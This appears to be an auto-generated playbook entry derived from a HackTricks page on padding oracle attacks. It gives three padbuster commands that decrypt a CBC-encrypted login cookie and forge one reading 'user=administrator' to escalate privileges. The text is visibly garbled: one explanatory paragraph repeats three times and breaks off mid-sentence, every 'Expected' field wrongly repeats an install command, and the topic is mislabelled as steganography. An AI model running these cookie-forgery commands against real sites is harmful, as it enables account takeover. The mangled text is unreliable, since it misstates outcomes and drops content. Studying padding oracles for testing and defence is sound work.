# Padding Oracle

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C4E24B703B8DF584`
> Repository: shishirsub10/hacktricks
> Original path: crypto-and-stego/padding-oracle-priv.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/crypto-and-stego/padding-oracle-priv.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: steganography

**Category:** `steganography`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

In CBC mode the previous encrypted block is used as IV to XOR with the next block: To decrypt CBC the opposite operations are done: Notice how it's needed to use an encryption key and an IV.

## Concept

Register and account and log in with this account .\ If you log in many times and always get the same cookie, there is probably something wrong in the application. The cookie sent back should be unique each time you log in. If the cookie is always the same, it will probably always be valid and there won't be anyway to invalidate it. Now, if you try to modify the cookie, you can see that you get an error from the application.\ But if you BF the padding (using padbuster for example) you manage to get another cookie valid for a different user. This scenario is highly probably vulnerable to padbuster.

## Objective

Reproduce the documented solution for Padding Oracle and recover the flag.

## Prerequisites

- Install: sudo apt-get install padbuster

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- How to exploit
- How to exploit (command 2)
- How to exploit (command 3)

## Phases

### exploitation: How to exploit

You could use https://github.com/AonCyberLabs/PadBuster to exploit this kind of vulnerability or just do In order to test if the cookie of a site is vulnerable you could try: Encoding 0 means that base64 is used (but others are available, check the help menu). You could also abuse this vulnerability to encrypt new data. For example, imagine that the content of the cookie is "_user=MyUsername_", then you may change it to "\_user=administrator\_" and escalate privileges inside the application. You

```bash
perl ./padBuster.pl http://{target_ip}/index.php "RVJDQrwUdTRWJUVUeBKkEA==" 8 -encoding 0 -cookies "login=RVJDQrwUdTRWJUVUeBKkEA=="
```

**Expected:** sudo apt-get install padbuster

### exploitation: How to exploit (command 2)

You could use https://github.com/AonCyberLabs/PadBuster to exploit this kind of vulnerability or just do In order to test if the cookie of a site is vulnerable you could try: Encoding 0 means that base64 is used (but others are available, check the help menu). You could also abuse this vulnerability to encrypt new data. For example, imagine that the content of the cookie is "_user=MyUsername_", then you may change it to "\_user=administrator\_" and escalate privileges inside the application. You

```bash
perl ./padBuster.pl http://{target_ip}/index.php "RVJDQrwUdTRWJUVUeBKkEA==" 8 -encoding 0 -cookies "login=RVJDQrwUdTRWJUVUeBKkEA==" -plaintext "user=administrator"
```

**Expected:** sudo apt-get install padbuster

### exploitation: How to exploit (command 3)

You could use https://github.com/AonCyberLabs/PadBuster to exploit this kind of vulnerability or just do In order to test if the cookie of a site is vulnerable you could try: Encoding 0 means that base64 is used (but others are available, check the help menu). You could also abuse this vulnerability to encrypt new data. For example, imagine that the content of the cookie is "_user=MyUsername_", then you may change it to "\_user=administrator\_" and escalate privileges inside the application. You

```bash
perl ./padBuster.pl http://{target_ip}/index.php "" 8 -encoding 0 -cookies "hcon=RVJDQrwUdTRWJUVUeBKkEA==" -error "Invalid padding"
```

**Expected:** sudo apt-get install padbuster

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `crypto-and-stego/padding-oracle-priv.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/crypto-and-stego/padding-oracle-priv.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
